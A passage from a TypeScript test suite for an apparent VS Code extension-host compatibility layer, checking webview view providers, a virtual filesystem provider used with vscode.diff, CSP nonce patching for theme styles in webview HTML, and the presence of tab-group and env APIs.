    vscode.window.registerWebviewViewProvider("acme.chatView", {
      resolveWebviewView: (wv: Record<string, any>) => { // eslint-disable-line @typescript-eslint/no-explicit-any
        resolvedWv = wv;
        wv.webview.options = { enableScripts: true, localResourceRoots: [Uri.file(path.join(extDir, "dist"))] };
      },
    });
    const wvEntry = hc.webviewViews.get("acme.chatView");
    expect(wvEntry).toBeDefined();
    const fakePanel = {
      id: 77,
      title: "Chat",
      html: "",
      options: { enableScripts: true, localResourceRoots: [Uri.file(extDir)] },
      webview: {
        html: "",
        get options() {
          return fakePanel.options;
        },
        set options(next: { enableScripts?: boolean; localResourceRoots?: Uri[] }) {
          fakePanel.options = { ...fakePanel.options, ...next };
          hc.rpc.notify("ui/webview", {
            op: "options",
            id: 77,
            roots: (next.localResourceRoots ?? []).map((u) => u.fsPath),
          });
        },
      },
    };
    wvEntry!.provider.resolveWebviewView(fakePanel, { state: undefined }, { isCancellationRequested: false, onCancellationRequested: () => ({ dispose: () => {} }) });
    expect(resolvedWv).toBe(fakePanel);
    expect(notifications.some((n) => n.m === "ui/webview" && (n.p as { op?: string; id?: number }).op === "options" && (n.p as { id?: number }).id === 77)).toBe(true);

    // 4. registerFileSystemProvider integrates with workspace.fs.readFile and vscode.diff
    hc.fsProviders = new Map();
    const memDisp = vscode.workspace.registerFileSystemProvider("_claude_fs_test", {
      readFile: () => Buffer.from("virtual-side-content", "utf8"),
      stat: () => ({ type: 1, ctime: 0, mtime: 0, size: 20 }),
      readDirectory: () => [],
      createDirectory: () => {},
      writeFile: () => {},
      delete: () => {},
      rename: () => {},
    });
    const bytes = await vscode.workspace.fs.readFile(Uri.parse("_claude_fs_test:///right.ts"));
    expect(Buffer.from(bytes).toString("utf8")).toBe("virtual-side-content");
    const reqSpy = vi.spyOn(hc.rpc, "request");
    await vscode.commands.executeCommand(
      "vscode.diff",
      Uri.parse("_claude_fs_test:///left.ts"),
      Uri.parse("_claude_fs_test:///right.ts"),
      "FS Diff"
    );
    const diffCall = reqSpy.mock.calls.find(([m]) => m === "ui/executeCommand");
    expect(diffCall).toBeDefined();
    expect(diffCall![1]).toMatchObject({
      command: "vscode.diff",
      args: [
        expect.objectContaining({ text: "virtual-side-content" }),
        expect.objectContaining({ text: "virtual-side-content" }),
        "FS Diff",
      ],
    });
    reqSpy.mockRestore();
    memDisp.dispose();

    // 5. prepareWebviewHtml patches style-src nonce, injects inline theme vars, and uses opaque sidebar bg
    const rawHtml = `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'nonce-abc123'; style-src 'self';"></head><body>ok</body></html>`;
    const prepared = prepareWebviewHtml(
      42,
      rawHtml,
      "app://alexel",
      { dark: true, vars: { "--vscode-sideBar-background": "#12151c", "--vscode-editor-background": "#0e1015" } },
      true
    );
    expect(prepared).toContain(`<style id="_alexelTheme" nonce="abc123">:root{color-scheme:dark;--vscode-sideBar-background:#12151c;--vscode-editor-background:#0e1015}</style>`);
    expect(prepared).toContain("style-src 'nonce-abc123' 'self'");
    expect(prepared).toContain("background-color:var(--vscode-sideBar-background,var(--vscode-editor-background))");
    expect(prepared).not.toContain("body{background-color:transparent");

    // 6. window.tabGroups.all MUST always return at least 1 editor group and env.onDidChangeShell MUST exist
    expect(vscode.window.tabGroups.all.length).toBeGreaterThanOrEqual(1);
    expect(vscode.window.tabGroups.activeTabGroup.isActive).toBe(true);
    expect(typeof vscode.env.onDidChangeShell).toBe("function");
    expect(typeof vscode.TabInputNotebookDiff).toBe("function");
    expect(typeof vscode.TabInputTerminal).toBe("function");
  });
});
